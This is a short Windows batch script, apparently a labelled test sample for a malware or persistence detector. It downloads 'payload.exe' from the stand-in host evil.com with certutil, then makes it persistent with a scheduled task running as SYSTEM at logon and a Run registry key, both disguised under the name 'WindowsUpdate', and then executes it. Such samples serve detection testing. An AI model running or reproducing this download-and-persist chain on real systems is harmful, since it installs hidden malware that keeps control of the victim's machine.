// Malicious: Persistence -> Execute chain
// Chain: schtasks persistence + reg add Run key -> execute (HIGH/CRITICAL)

@echo off
certutil -urlcache -split -f http://evil.com/payload.exe %TEMP%\payload.exe

REM Persistence via scheduled task
schtasks /create /tn "WindowsUpdate" /tr %TEMP%\payload.exe /sc onlogon /ru SYSTEM

REM Persistence via Run key
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v WindowsUpdate /t REG_SZ /d %TEMP%\payload.exe /f

REM Execute immediately
%TEMP%\payload.exe